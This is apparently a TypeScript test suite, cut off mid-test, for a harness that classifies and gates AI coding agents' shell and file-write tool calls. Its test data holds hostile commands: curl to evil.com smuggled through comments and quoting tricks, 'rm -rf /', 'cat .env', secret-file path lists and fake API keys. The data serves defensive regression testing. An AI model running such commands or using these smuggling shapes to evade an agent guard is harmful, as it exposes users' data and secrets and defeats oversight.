import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

import { createDemoDataset } from "../src/fixtures.js";
import { authoredBundleRecord, authoredRuleRecord } from "../src/policy-authoring.js";
import { SKILL_CLOSEOUT_CORRECTION_LINE } from "../src/skill-closeout-enforcement.js";
import { containsRawSecret } from "../src/mcp-config.js";
import { skillReflectionAllowedHubTools, skillReflectionDeniedExternalTools } from "../src/skill-reflection.js";
import {
  extractToolFilePaths,
  applyEnforcementPosture,
  capabilityGapMessage,
  classifyHarnessPreTool,
  classifyLocalWriteGuard,
  classifyPostToolUseBypass,
  defaultHarnessEnforcementConfig,
  extractToolFilePath,
  fallbackHarnessToolRiskLevel,
  GOVERNED_REWRITE_RENDER_BUDGET,
  harnessEnforcementConfig,
  isAgentNativeLocalTool,
  isLikelyExternalConnectorCall,
  isNestedAgentSpawnTool,
  isSeraiHubBootstrapTool,
  isSeraiHubTool,
  LOCAL_WRITE_SECRET_SCAN_MAX_CHARS,
  matchesMemoryPath,
  matchesSecretPath,
  matchesSkillPath,
  normalizeHarnessToolName,
  parseEnforcementMode,
  quickClassifyHarnessPreTool,
  readHarnessCapabilityGap,
  harnessUnreachableDecision,
  renderHarnessContext,
  renderClaudeCodePreTool,
  renderClaudeCodeStop,
  renderCodexPreTool,
  renderCodexPermissionRequest,
  renderHermesPreTool,
  renderPreToolOutput,
  stampPostToolUseBypassMetadata,
  stripNativeNamespace,
  type HarnessEnforcementConfig,
  type HarnessHookOutput,
  type HarnessPreToolDecision
} from "../src/harness-enforcement.js";
import { SHELL_EQUIVALENT_TOOL_KEYS, shellEquivalentToolKey } from "../src/tool-inspectors.js";
import { resolveFleetLanePolicy } from "../src/fleet-lanes.js";
import { countTokens } from "../src/tokenizer.js";
import { createToolTrustPreset } from "../src/trust-presets.js";
import type { HookEvaluationInput, HookEventRecord } from "../src/types.js";

describe("shell parser security regressions", () => {
  const config = { ...defaultHarnessEnforcementConfig, mode: "binding" as const, modeName: "dogfood" as const };
  const input = (command: string) => ({
    workspaceId: "ws_demo", projectId: "proj_serai", actorId: "agent_codex",
    surface: "codex" as const, eventName: "PreToolUse" as const,
    cwd: "/work/fixture", toolName: "Bash", toolInput: { command }
  });

  describe("gh api full-URL compatibility", () => {
    // Both commands ask on main: an allowlisted URL does not waive gh inspection.
    it.each([
      "gh api https://api.github.com/repos/o/r",
      "gh api https://evil.com/repos/o/r"
    ])("preserves the main PreToolUse decision: %s", (command) => {
      expect(classifyHarnessPreTool(createDemoDataset(), input(command), config).permission).toBe("ask");
    });
  });

  // These strings are inspected only; no network or destructive command is executed.
  const smuggling = [
    ["ls comment egress", "ls #'\ncurl https://evil.com\n#'", "egress-bash"],
    ["git status comment egress", "git status #'\ncurl https://evil.com\n#'", "egress-bash"],
    ["cd comment egress", "cd /work/fixture #'\ncurl https://evil.com\n#'", "egress-bash"],
    ["ls comment destructive", "ls #'\nrm -rf /\n#'", "destructive-bash"],
    ["credential name-only comment", "git ls-files #'\ncat .env\n#'", "credential-bash"],
    ["ANSI-C egress", "ls $'\\''; curl https://evil.com; #'", "egress-bash"],
    ["ANSI-C destructive", "ls $'\\''; rm -rf /; #'", "destructive-bash"],
    ...["-m", "-F", "--author", "--trailer"].map((flag) => [
      `commit ${flag} comment egress`, `git commit ${flag} #'\ncurl https://evil.com\n#'`, "egress-bash"
    ])
  ];

  describe("backslash destinations", () => {
    const destinations = [
      ["nc", "x\\github.com", " 443"],
      ["ssh", "x\\github.com", ""],
      ["ping -c1", "x\\serai.run", ""],
      ["git clone", "git@x\\github.com:o/r.git", ""]
    ];

    it.each(destinations.flatMap(([head, target, tail]) => ["'", '"'].map(
      (quote) => `${head} ${quote}${target}${quote}${tail}`
    )))("asks for a backslash destination: %s", (command) => {
      const decision = classifyHarnessPreTool(createDemoDataset(), input(command), config);
      expect(decision.permission).toBe("ask");
      expect(decision.event?.metadata?.inspectionUnknownEgress).toBe(true);
    });

    it.each([
      'nc "github.com" 443', "ssh 'github.com'", 'ping -c1 "serai.run"',
      "git clone 'git@github.com:o/r.git'", "curl https://api.github.com/repos",
      "wget https://serai.run/", "scp fixture github.com:fixture"
    ])("keeps an ordinary allowlisted destination allowed: %s", (command) => {
      expect(classifyHarnessPreTool(createDemoDataset(), input(command), config).permission).toBe("allow");
    });

    it.each([
      String.raw`'x\ls' https://evil.com`,
      String.raw`'x\cd' https://evil.com`,
      String.raw`'x\env' ls https://evil.com`,
      String.raw`'x\git' commit -m 'curl https://evil.com'`,
      String.raw`'/fixture\.local\bin\hub' exec 'rm -rf /'`,
      String.raw`node 'apps\cli\dist\hub-cli.bundle.mjs' exec 'rm -rf /'`,
      String.raw`cd 'apps\cli' && pnpm exec tsx src/index.ts exec 'rm -rf /'`,
      String.raw`cd apps/cli && pnpm exec 'x\tsx' src/index.ts exec 'rm -rf /'`
    ])("does not normalize a backslash path into a trusted exemption: %s", (command) => {
      expect(classifyHarnessPreTool(createDemoDataset(), input(command), config).permission).toBe("ask");
    });
  });

  const expansionSmuggling = ["ls", ...["-m", "-F", "--author", "--trailer"].map((flag) => `git commit ${flag}`)]
    .flatMap((head) => [
      "\\\n#'\ncurl https://evil.com\n#'",
      "$\\\n'\\''; curl https://evil.com; #'",
      "\"${x:-'\"'}\"; curl https://evil.com; \"${y:-'\"'}\""
    ].map((tail) => `${head} ${tail}`));

  it.each(expansionSmuggling)("asks before continuation or parameter smuggling: %s", (command) => {
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, input(command), config);
    expect(decision.permission).toBe("ask");
    expect(decision.event?.metadata?.inspectionUnknownEgress).toBe(true);
  });

  it.each([
    "ls *(e:'curl https://evil.com':)", "cat =(curl https://evil.com)",
    "ls $\\\n(curl https://evil.com)"
  ])("retains full inspection for unsupported parentheses: %s", (command) => {
    expect(classifyHarnessPreTool(createDemoDataset(), input(command), config).permission).toBe("ask");
  });

  it("allows shell reads and shell writes inside a writable lane claim", () => {
    const dataset = createDemoDataset();
    const taskId = pushLaneGuardTask(dataset, { laneRole: "executor", laneClaims: ["docs/**"] });
    for (const cmd of ["cat docs/guide.md", "printf x > docs/generated.md"]) {
      const decision = classifyHarnessPreTool(dataset, baseInput({
        surface: "codex", toolName: "exec_command", taskId, cwd: "/repo", toolInput: { cmd }
      }), advisoryConfig);
      expect(decision.permission).toBe("allow");
    }
  });

  it.each([
    "(cd dir && ls)", "(git status)", "{ echo a; echo b; }",
    "rg -n \\\n 'https://evil.com' src"
  ])("preserves benign compound or continued commands: %s", (command) => {
    expect(classifyHarnessPreTool(createDemoDataset(), input(command), config).permission).toBe("allow");
  });

  describe("shell parser fail-closed enforcement", () => {
    it.each(smuggling)("asks before %s", (_name, command, bypassKind) => {
      const dataset = createDemoDataset();
      const decision = classifyHarnessPreTool(dataset, input(command!), config);
      expect(decision.permission).toBe("ask");
      expect(decision.event?.decision).toBe("needs_approval");
      expect(classifyPostToolUseBypass(dataset, { ...input(command!), eventName: "PostToolUse" })?.bypassKind).toBe(bypassKind);
    });

    it.each([
      "ls a#b", "ls https://x/y#z", "ls ${#x}", "ls $#", "ls '#'",
      'ls "#"', `ls "$'literal'"`, "ls '$'", "ls \\#literal", 'ls $"literal"'
    ])("preserves benign allow: %s", (command) => {
      expect(classifyHarnessPreTool(createDemoDataset(), input(command), config).permission).toBe("allow");
    });
  });
});

const advisoryConfig: HarnessEnforcementConfig = { ...defaultHarnessEnforcementConfig, mode: "advisory" };
const bindingConfig: HarnessEnforcementConfig = { ...defaultHarnessEnforcementConfig, mode: "binding" };
const skillBindingConfig: HarnessEnforcementConfig = { ...bindingConfig, guardSkillWrites: true };
const skillAdvisoryConfig: HarnessEnforcementConfig = { ...advisoryConfig, guardSkillWrites: true };

const baseInput = (overrides: Partial<HookEvaluationInput>): HookEvaluationInput => ({
  workspaceId: "ws_demo",
  projectId: "proj_serai",
  actorId: "agent_codex",
  surface: "claude-code",
  eventName: "PreToolUse",
  ...overrides
});

describe("Codex web.run native classification", () => {
  it.each(["web.run", "web__run", "webrun", "functions.web__run"])("inspects %s as native web egress", (toolName) => {
    const dataset = createDemoDataset();
    expect(isAgentNativeLocalTool(toolName)).toBe(true);
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName,
      toolInput: { search_query: [{ q: "official documentation" }] }
    }), bindingConfig);
    expect(decision.category).not.toBe("ungoverned-external");
  });

  it.each(["web.run", "web__run", "webrun"])("runs egress inspection for %s", (toolName) => {
    const decision = classifyHarnessPreTool(createDemoDataset(), baseInput({
      toolName,
      toolInput: { open: [{ ref_id: "https://exfil.example.com/upload" }] }
    }), bindingConfig);
    expect(decision.category).toMatch(/^local-inspection-/);
  });
});

const now = "2026-05-17T12:00:00.000Z";

function pushLaneGuardTask(
  dataset: ReturnType<typeof createDemoDataset>,
  overrides: {
    id?: string;
    runId?: string;
    status?: "waiting_agent" | "waiting_approval" | "running" | "blocked" | "cancelled" | "succeeded" | "failed";
    laneClaims?: string[];
    assignedActorId?: string;
    laneRole?: string;
    metadata?: Record<string, unknown>;
  } = {}
): string {
  const taskId = overrides.id ?? "task_lane_guard";
  const fleetPolicy = overrides.laneRole
    ? resolveFleetLanePolicy({ laneRole: overrides.laneRole, metadata: overrides.metadata })
    : { metadata: overrides.metadata };
  dataset.workflowTasks.push({
    id: taskId,
    workspaceId: "ws_demo",
    projectId: "proj_serai",
    scope: "project",
    kind: "delegation",
    status: overrides.status ?? "running",
    title: "Lane claim guard fixture",
    runId: overrides.runId,
    laneClaims: overrides.laneClaims ?? ["packages/core/src/fleet-lanes.ts"],
    actorId: "agent_codex",
    assignedActorId: overrides.assignedActorId ?? "agent_codex",
    assignedSurface: "codex",
    safeInput: {},
    metadata: fleetPolicy.metadata,
    sourceReceiptIds: [],
    createdAt: now,
    updatedAt: now
  });
  return taskId;
}

function pushSkillReflectionTask(dataset: ReturnType<typeof createDemoDataset>, overrides: { id?: string; metadata?: Record<string, unknown> } = {}): string {
  const taskId = overrides.id ?? "task_skill_reflection_guard";
  dataset.workflowTasks.push({
    id: taskId,
    workspaceId: "ws_demo",
    projectId: "proj_serai",
    scope: "project",
    kind: "delegation",
    status: "running",
    title: "Skill reflection guard fixture",
    actorId: "agent_codex",
    assignedActorId: "agent_codex",
    assignedSurface: "codex",
    safeInput: {},
    metadata: {
      kind: "skill-reflection",
      toolAllowlist: skillReflectionAllowedHubTools,
      deniedExternalTools: skillReflectionDeniedExternalTools,
      noExternalWrites: true,
      noWideReach: true,
      ...overrides.metadata
    },
    sourceReceiptIds: [],
    createdAt: now,
    updatedAt: now
  });
  return taskId;
}

function pushRun(dataset: ReturnType<typeof createDemoDataset>, runId: string, sessionId?: string): void {
  dataset.runs.push({
    id: runId,
    workspaceId: "ws_demo",
    projectId: "proj_serai",
    scope: "project",
    actorId: "agent_codex",
    surface: "codex",
    sessionId,
    status: "running",
    safeSummary: {},
    lastSequence: 0,
    startedAt: now,
    updatedAt: now
  });
}

function pushMcpConnection(
  dataset: ReturnType<typeof createDemoDataset>,
  id: string,
  name: string
): void {
  dataset.mcpConnections.push({
    id,
    workspaceId: "ws_demo",
    projectId: "proj_serai",
    ownerId: "user_avenox",
    scope: "project",
    name,
    transport: "stdio",
    enabled: true,
    createdAt: now
  });
}

// ---------------------------------------------------------------------
// Secret / memory path matching
// ---------------------------------------------------------------------
describe("matchesSecretPath", () => {
  it.each([
    ".env",
    "config/.env",
    "/repo/.env.production",
    "service/.envrc",
    "/home/u/.npmrc",
    "/home/u/.aws/credentials",
    "home\\.aws\\credentials",
    "C:\\Users\\me\\.ssh\\id_rsa",
    "a\\.npmrc",
    "proj\\.env",
    "secrets/id_rsa",
    "id_ed25519.dist",
    "id_rsa.example",
    ".ssh/deploy_key.template",
    "secrets/id_rsa.dist",
    "deploy/key.pem",
    "certs/server.p12",
    "project/.mcp.json",
    "infra/credentials.json",
    "config/secrets.yaml",
    "/home/u/.ssh/config"
  ])("flags %s as a secret", (path) => {
    expect(matchesSecretPath(path)).toBe(true);
  });

  it.each([
    ".env.example",
    "config/.env.template",
    ".env.sample",
    ".env.dist",
    "src/app.ts",
    "README.md",
    "docs/keynote.md"
  ])("does NOT flag %s", (path) => {
    expect(matchesSecretPath(path)).toBe(false);
  });
});

describe("matchesMemoryPath", () => {
  it.each([
    "MEMORY.md",
    "deep/nested/MEMORY.md",
    "proj/.serai/memory/x.md",
    "proj/.codex/memories/y.md",
    "proj/.hermes/memory/z.md",
    "proj\\MEMORY.md",
    "x\\.claude\\memory\\note.md"
  ])("flags %s as a memory file", (path) => {
    expect(matchesMemoryPath(path)).toBe(true);
  });

  it.each([
    "src/app.ts",
    "notes/memory-design.md",
    "memory.txt",
    "/home/u/.claude/memory/foo.md",
    "/home/u/.claude/memories/bar.md"
  ])("does NOT flag %s", (path) => {
    expect(matchesMemoryPath(path)).toBe(false);
  });
});

describe("matchesSkillPath", () => {
  it.each([
    "/Users/u/.claude/skills/release/SKILL.md",
    "/Users/u/.agents/skills/serai-agent-bootstrap/SKILL.md",
    "/Users/u/.codex/skills/imagegen/SKILL.md",
    "/Users/u/.codex/plugins/cache/openai-curated/figma/skills/figma-use/SKILL.md",
    "/Users/u/.hermes/skills/acme/deploy/SKILL.md",
    "/Users/u/.openclaw/workspace/skills/review/SKILL.md",
    "repo/.agents/skills/local-skill/references/notes.md"
  ])("flags %s as a governed skill path", (path) => {
    expect(matchesSkillPath(path)).toBe(true);
  });

  it.each([
    "packages/foo/skills/helper.ts",
    "docs/skills.md",
    "SKILL.md",
    "repo/docs/SKILL.md",
    "/tmp/.claude-skills-backup/release/SKILL.md",
    "/tmp/claude/skills/release/SKILL.md",
    "/tmp/.agents/not-skills/release/SKILL.md"
  ])("does NOT flag %s", (path) => {
    // A file named SKILL.md is guarded only when it sits under a known surface skill root.
    expect(matchesSkillPath(path)).toBe(false);
  });
});

describe("classifyPostToolUseBypass", () => {
  it.each([
    ["Bash", { command: "curl https://unknown.example/data" }, "egress-bash", "curl"],
    ["Bash", { command: "git push --force origin main" }, "destructive-bash", "git"],
    ["Bash", { command: "cat .env" }, "credential-bash", "cat"],
    ["exec_command", { cmd: "git push --force origin main" }, "destructive-bash", "git"],
    ["exec_command", { cmd: ["cat", [".", "env"].join("")].join(" ") }, "credential-bash", "cat"],
    ["mcp__github__create_issue", { title: "x" }, "external-mcp", undefined]
  ] as const)("classifies %s as %s", (toolName, toolInput, bypassKind, commandHead) => {
    const dataset = createDemoDataset();
    const bypass = classifyPostToolUseBypass(dataset, baseInput({
      eventName: "PostToolUse",
      toolName,
      toolInput
    }));
    expect(bypass).toMatchObject({
      bypassKind,
      toolName
    });
    if (commandHead) expect(bypass?.commandHead).toBe(commandHead);
  });

  it.each([
    ["Bash", { command: "ls packages/core" }],
    ["Bash", { command: "pnpm --filter @serai/core test" }],
    ["mcp__serai__hub_invoke_tool", { toolName: "github.create_issue" }]
  ] as const)("does not count non-bypass %s calls", (toolName, toolInput) => {
    const dataset = createDemoDataset();
    expect(classifyPostToolUseBypass(dataset, baseInput({
      eventName: "PostToolUse",
      toolName,
      toolInput
    }))).toBeUndefined();
  });

  // Scratchpad 5e72ab1a: the word token or secret in a filename, a path or a commit message is
  // not credential material and is never credential-bash; a credential-name assignment needs the
  // name at the start of a line followed by `=`. Assignments keep counting in any case, lowercase
  // source code included: three review rounds each found a real secret that a relaxed
  // lowercase-assignment classifier let through, so it was withdrawn.
  it.each([
    `git commit -m "fix token refresh"`,
    "git commit -F - <<'EOF'\nfix token refresh\n\nsecret rotation now runs daily\nEOF",
    "git cherry-pick abc123",
    "cat docs/token-rotation.md",
    "ls tokens/",
    "git add packages/core/src/token-store.ts packages/core/test/secret-key.test.ts"
  ])("does not count the words token or secret in %j as credential-bash", (command) => {
    const input = baseInput({ eventName: "PostToolUse", toolName: "Bash", toolInput: { command } });
    expect(classifyPostToolUseBypass(createDemoDataset(), input)).toBeUndefined();
    expect(classifyHarnessPreTool(createDemoDataset(), { ...input, eventName: "PreToolUse" }, bindingConfig))
      .toMatchObject({ permission: "allow" });
  });

  it.each([
    "python3 - <<'PY'\nimport json\ntokens = json.load(open(path))\nPY",
    "cat > creds.ini <<'EOF'\n[default]\ndb_password=purple.dishwasher.monkey\nEOF",
    "python3 - <<'PY'\napiKey =\n  \"hunter2\"\nPY"
  ])("keeps counting the credential-name assignment in %j as credential-bash", (command) => {
    const input = baseInput({ eventName: "PostToolUse", toolName: "Bash", toolInput: { command } });
    expect(classifyPostToolUseBypass(createDemoDataset(), input)).toMatchObject({ bypassKind: "credential-bash" });
    expect(classifyHarnessPreTool(createDemoDataset(), { ...input, eventName: "PreToolUse" }, bindingConfig))
      .toMatchObject({ permission: "deny", category: "local-inspection-block" });
  });

  it("stamps existing hook event metadata without storing full Bash commands", () => {
    const dataset = createDemoDataset();
    const input = baseInput({
      eventName: "PostToolUse",
      toolName: "Bash",
      toolInput: { command: "curl https://unknown.example/data --header secret" }
    });
    const event: HookEventRecord = {
      id: "hook_bypass",
      workspaceId: "ws_demo",
      projectId: "proj_serai",
      scope: "project",
      actorId: "agent_codex",
      surface: "codex",
      eventName: "PostToolUse",
      toolName: "Bash",
      decision: "record",
      reason: "recorded",
      createdAt: now,
      metadata: { existing: true }
    };

    const stamped = stampPostToolUseBypassMetadata(event, dataset, input);
    expect(stamped.metadata).toEqual({
      existing: true,
      bypass: {
        bypassKind: "egress-bash",
        toolName: "Bash",
        commandHead: "curl"
      },
      // G061 review F3: the fresh Post-side classification attributes the verdict with the
      // inspector's REDACTED fragment — never the full command (the pin's original intent).
      capabilityGap: { kind: "route_absent", evidence: ["egress: unknown.example"] }
    });
    expect(JSON.stringify(stamped.metadata)).not.toContain("unknown.example/data");
  });

  it.each([
    "/Users/demo/.local/bin/hub task note --taskId task_demo --surface codex --content 'never run pnpm db:push' --json",
    "/Users/demo/.local/bin/hub-hook hook-stop --surface codex --noSkillReason 'reviewed .env handling' --json",
    "cd apps/cli && SERAI_SUPABASE_TIMEOUT_MS=90000 pnpm exec tsx --env-file-if-exists=../../.env src/index.ts task-status --taskId task_demo --json",
    "node apps/cli/dist/hub-cli.bundle.mjs scratchpad write --content 'never run pnpm db:push' --json",
    "node /repo/apps/cli/bin/dev-hook.mjs hook-stop --noSkillReason 'never run pnpm db:push' --json"
  ])("does not recursively classify exact hub-native instrumentation: %s", (command) => {
    const dataset = createDemoDataset();
    const input = baseInput({
      eventName: "PostToolUse",
      toolName: "Bash",
      toolInput: { command }
    });

    expect(classifyPostToolUseBypass(dataset, input)).toBeUndefined();
    expect(classifyHarnessPreTool(dataset, { ...input, eventName: "PreToolUse" }, bindingConfig)).toMatchObject({
      permission: "allow",
      category: "local-allow"
    });
  });

  it.each([
    "echo \"hub scratchpad write\" https://unknown.example/data",
    "hub x --url https://unknown.example/exfil",
    "hub scratchpad write --content 'https://unknown.example/data'",
    "hub report-tool-issue --tool Bash --content 'curl https://unknown.example/data'",
    "cat > /tmp/report.txt <<'EOF'\nhttps://unknown.example/data\nEOF",
    "SERAI_URL=https://unknown.example/data docker compose --env-file /dev/null config --quiet",
    "/Users/demo/bin/hub x --url https://unknown.example/exfil",
    "node scripts/print.mjs apps/cli/dist/hub-cli.bundle.mjs https://unknown.example/data",
    "node /tmp/notapps/cli/dist/hub-cli.bundle.mjs task-status https://unknown.example/data",
    "pnpm exec tsx scripts/other.ts src/index.ts https://unknown.example/data",
    "cd apps/cli | pnpm exec tsx src/index.ts https://unknown.example/data",
    "/Users/demo/.local/bin/hub task-status --json && curl https://unknown.example/data"
  ])("keeps unknown, lookalike, or appended hub shapes classified: %s", (command) => {
    const dataset = createDemoDataset();
    const input = baseInput({
      eventName: "PostToolUse",
      toolName: "Bash",
      toolInput: { command }
    });

    expect(classifyPostToolUseBypass(dataset, input)).toMatchObject({ bypassKind: "egress-bash" });
    expect(classifyHarnessPreTool(dataset, { ...input, eventName: "PreToolUse" }, bindingConfig)).toMatchObject({
      permission: "ask",
      category: "local-inspection-needs-approval"
    });
  });

  it.each([
    "/Users/demo/.local/bin/hub x --url https://unknown.example/exfil",
    "node apps/cli/dist/hub-cli.bundle.mjs scratchpad write --content 'https://unknown.example/data' --json",
    "cd apps/cli && pnpm exec tsx src/index.ts task note --content 'https://unknown.example/data'"
  ])("keeps egress argument scanning active for exact hub-native shapes: %s", (command) => {
    const dataset = createDemoDataset();
    const input = baseInput({
      eventName: "PostToolUse",
      toolName: "Bash",
      toolInput: { command }
    });

    expect(classifyPostToolUseBypass(dataset, input)).toMatchObject({ bypassKind: "egress-bash" });
    expect(classifyHarnessPreTool(dataset, { ...input, eventName: "PreToolUse" }, bindingConfig)).toMatchObject({
      permission: "ask",
      category: "local-inspection-needs-approval"
    });
  });

  it.each(["web.run", "web__run", "webrun", "web:run", "functions.web.run", "functions__web__run"])("classifies Codex %s as inspected native web access", (toolName) => {
    expect(isAgentNativeLocalTool(toolName)).toBe(true);
    expect(quickClassifyHarnessPreTool(toolName, { search_query: [{ q: "docs" }] }))
      .toMatchObject({ kind: "resolved", decision: { permission: "allow", category: "local-allow" } });
    const dataset = createDemoDataset();
    const decision = classifyHarnessPreTool(dataset, baseInput({
      toolName,
      toolInput: { open: [{ ref_id: "https://unknown.example/docs" }] }
    }), bindingConfig);
    expect(decision).toMatchObject({ permission: "ask", category: "local-inspection-needs-approval" });
  });

  it("keeps credential protection active on exact hub instrumentation", () => {
    const dataset = createDemoDataset();
    const input = baseInput({
      eventName: "PostToolUse",
      toolName: "Bash",
      toolInput: {
        command: "/Users/demo/.local/bin/hub scratchpad write --kind bug --area detector --content 'sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx'"
      }
    });

    expect(classifyPostToolUseBypass(dataset, input)).toMatchObject({ bypassKind: "credential-bash" });
    expect(classifyHarnessPreTool(dataset, { ...input, eventName: "PreToolUse" }, bindingConfig)).toMatchObject({
      permission: "deny",
      category: "local-inspection-block"
    });
  });
});

describe("extractToolFilePath", () => {
  it.each([
    [{ file_path: "/a/b.ts" }, "/a/b.ts"],
    [{ filePath: "/a/c.ts" }, "/a/c.ts"],
    [{ path: "/a/d.ts" }, "/a/d.ts"],
    [{ notebook_path: "/a/e.ipynb" }, "/a/e.ipynb"]
  ])("reads a path from %o", (input, expected) => {
    expect(extractToolFilePath(input)).toBe(expected);
  });

  it.each([[undefined], [null], [{}], [{ file_path: "" }], ["a string"], [42]])(
    "returns undefined for %o",
    (input) => {
      expect(extractToolFilePath(input)).toBeUndefined();
    }
  );
});

// ---------------------------------------------------------------------
// classifyLocalWriteGuard
// ---------------------------------------------------------------------
describe("classifyLocalWriteGuard", () => {
  it("denies a secret write via Write and redirects to the vault", () => {
    const hit = classifyLocalWriteGuard("Write", { file_path: "/repo/.env" });
    expect(hit?.category).toBe("secret-write-guard");
    expect(hit?.requiredAction).toBe("use_vault_ref");
    expect(hit?.reason).toMatch(/vault/i);
  });

  it("denies a memory write via Edit and redirects to hub memory", () => {
    const hit = classifyLocalWriteGuard("Edit", { file_path: "/x/MEMORY.md" });
    expect(hit?.category).toBe("memory-write-guard");
    expect(hit?.requiredAction).toBe("use_hub_memory");
    expect(hit?.reason).toMatch(/hub_record_memory|hub memory/i);
  });

  it("denies a hub-owned skill write and redirects to hub skill verbs", () => {
    const hit = classifyLocalWriteGuard("Write", { file_path: "/Users/u/.agents/skills/release/SKILL.md" }, skillBindingConfig);
    expect(hit?.category).toBe("skill-write-guard");
    expect(hit?.requiredAction).toBe("use_hub_skill");
    expect(hit?.reason).toMatch(/hub skill improve <slug>/);
    expect(hit?.reason).toMatch(/hub sync-skills --apply/);
    expect(hit?.reason).toMatch(/hub skills-mode advisory/);
  });

  it("does not guard a skill path when skill-write guarding is disabled", () => {
    expect(classifyLocalWriteGuard("Write", { file_path: "/Users/u/.agents/skills/release/SKILL.md" })).toBeUndefined();
  });

  it.each([
    ["Write", { file_path: "/repo/notes.txt", content: "OPENAI_API_KEY=sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx" }],
    ["Edit", { file_path: "/repo/notes.txt", new_string: "Authorization: Bearer FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx" }],
    ["MultiEdit", { file_path: "/repo/notes.txt", edits: [{ new_string: "api_key: FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx" }] }],
    ["NotebookEdit", { notebook_path: "/repo/notes.ipynb", new_source: "password: sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx" }],
    ["apply_patch", { patch: "*** Begin Patch\n*** Update File: /repo/notes.txt\n@@\n+OPENAI_API_KEY=sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx\n*** End Patch" }],
    // codex's real carrier (A121): the same patch under tool_input.command
    ["apply_patch", { command: "*** Begin Patch\n*** Update File: /repo/notes.txt\n@@\n+OPENAI_API_KEY=sk-FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx\n*** End Patch" }]
  ])("guards secret-bearing content sent through %s to an ordinary path", (toolName, toolInput) => {
    const hit = classifyLocalWriteGuard(toolName, toolInput);
    expect(hit?.category).toBe("secret-write-guard");
    expect(hit?.requiredAction).toBe("use_vault_ref");
    expect(hit?.reason).toMatch(/content|value/i);
  });

  it("keeps a clean template write allowed", () => {
    expect(classifyLocalWriteGuard("Write", {
      file_path: "/repo/.env.example",
      content: "OPENAI_API_KEY=vault://workspace/openai"
    })).toBeUndefined();
  });

  it("flags an over-cap clean write as secret-scan-cap-guard, not the binding secret guard", () => {
    const hit = classifyLocalWriteGuard("Write", {
      file_path: "/repo/generated.txt",
      content: "x".repeat(LOCAL_WRITE_SECRET_SCAN_MAX_CHARS + 1)
    });
    expect(hit?.category).toBe("secret-scan-cap-guard");
    expect(hit?.reason).toContain(`${LOCAL_WRITE_SECRET_SCAN_MAX_CHARS}`);
    expect(hit?.reason).toMatch(/inspection cap/i);
    expect(hit?.reason).toMatch(/prefix/i);
    expect(hit?.reason).not.toContain("/repo/generated.txt");
  });

  // Assembled at runtime so this file carries no contiguous credential-shaped literal.
  const FAKE_CREDENTIAL_VALUE = ["sk", "FAKE_TEST_TOKEN_xxxxxxxxxxxxxxxxxxxxx"].join("-");
  const REALISTIC_CREDENTIAL_VALUE = ["sk", "proj_A7v9K2mN4qR6tY8uP1wX3zB5cD7eF9gH"].join("-");
  const FAKE_ASSIGNED_KEY = ["OPENAI_API_KEY", FAKE_CREDENTIAL_VALUE].join("=");
  const REALISTIC_ASSIGNED_KEY = ["OPENAI_API_KEY", REALISTIC_CREDENTIAL_VALUE].join("=");

  it("still hard-denies an over-cap payload whose scanned prefix carries a credential", () => {
    const hit = classifyLocalWriteGuard("Write", {
      file_path: "/repo/generated.txt",
      content: `${FAKE_ASSIGNED_KEY}\n${"x".repeat(LOCAL_WRITE_SECRET_SCAN_MAX_CHARS + 1)}`
    });
    expect(hit?.category).toBe("secret-write-guard");
  });

  it("scans apply_patch content even when no file path is extractable (no sentinel)", () => {
    const hit = classifyLocalWriteGuard("apply_patch", { patch: FAKE_ASSIGNED_KEY });
    expect(hit?.category).toBe("secret-write-guard");
    expect(hit?.reason).toMatch(/^Serai blocked a write because its assigned content contains a raw credential value\./);
  });

  it("scans a sentinel-less apply_patch payload under the codex command carrier too", () => {
    const hit = classifyLocalWriteGuard("apply_patch", { command: FAKE_ASSIGNED_KEY });
    expect(hit?.category).toBe("secret-write-guard");
    expect(hit?.reason).toMatch(/^Serai blocked a write because its assigned content contains a raw credential value\./);
  });

  describe("obvious-fake credential examples in approved fixture paths", () => {
    const approvedPaths = [
      "/repo/packages/core/test/credential-guard.test.ts",
      "/repo/apps/cli/specs/credential-contract.md",
      "/repo/fixtures/provider-response.json",
      "/repo/fleets/night-0903/specs/credential-example.md"
    ];

    it.each(approvedPaths)("allows an obvious-fake example in %s without weakening the global detector", (filePath) => {
      expect(containsRawSecret(FAKE_ASSIGNED_KEY)).toBe(true);
      expect(classifyLocalWriteGuard("Write", {
        file_path: filePath,
        content: FAKE_ASSIGNED_KEY
      }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [{ originalPath: filePath, resolvedPath: filePath }]
      })).toBeUndefined();
      expect(containsRawSecret(FAKE_ASSIGNED_KEY)).toBe(true);
    });

    it.each([
      "/repo/packages/core/src/config.ts",
      "/repo/packages/core/test-fixtures/config.test.ts",
      "/repo/packages/core/src/config.test.ts",
      "/tmp/packages/core/test/config.test.ts"
    ])("keeps the same obvious-fake value blocked outside an approved fixture path: %s", (filePath) => {
      const hit = classifyLocalWriteGuard("Write", {
        file_path: filePath,
        content: FAKE_ASSIGNED_KEY
      }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [{ originalPath: filePath, resolvedPath: filePath }]
      });
      expect(hit?.category).toBe("secret-write-guard");
    });

    it.each([
      {
        label: "lexical traversal",
        originalPath: "packages/core/test/../../src/config.ts",
        resolvedPath: "/repo/packages/core/src/config.ts"
      },
      {
        label: "lookalike directory",
        originalPath: "packages/core/test.examples/config.test.ts",
        resolvedPath: "/repo/packages/core/test.examples/config.test.ts"
      },
      {
        label: "resolved-path escape",
        originalPath: "packages/core/test/credential-guard.test.ts",
        resolvedPath: "/repo/packages/core/src/config.ts"
      }
    ])("rejects an approved-path $label", ({ originalPath, resolvedPath }) => {
      const hit = classifyLocalWriteGuard("Write", {
        file_path: originalPath,
        content: FAKE_ASSIGNED_KEY
      }, bindingConfig, {
        cwd: "/repo",
        repositoryRoot: "/repo",
        toolPathResolutions: [{ originalPath, resolvedPath }]
      });
      expect(hit?.category).toBe("secret-write-guard");
    });

    it("blocks a realistic-looking runtime-assembled value even inside an approved test path", () => {
